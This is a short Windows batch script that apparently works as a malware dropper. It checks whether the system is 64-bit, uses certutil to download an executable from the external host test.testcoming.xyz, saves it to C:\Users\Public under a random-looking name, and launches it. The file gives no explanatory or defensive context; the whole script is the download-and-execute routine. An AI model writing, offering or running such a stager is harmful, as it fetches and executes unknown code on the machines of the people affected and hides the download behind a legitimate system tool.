@echo off
setlocal enabledelayedexpansion

set u64="http://test.testcoming.xyz:80/release/x64.exe"
set u32="http://test.testcoming.xyz:80/release/x86.exe"
set v="C:\Users\Public\f528764dws.exe"
del %v%
for /f "tokens=*" %%A in ('wmic os get osarchitecture ^| findstr 64') do (
    set "ARCH=64"
)
if "%ARCH%"=="64" (
    certutil.exe -urlcache -split -f %u64% %v%
) else (
    certutil.exe -urlcache -split -f %u32% %v%
)

start "" %v%
exit /b 0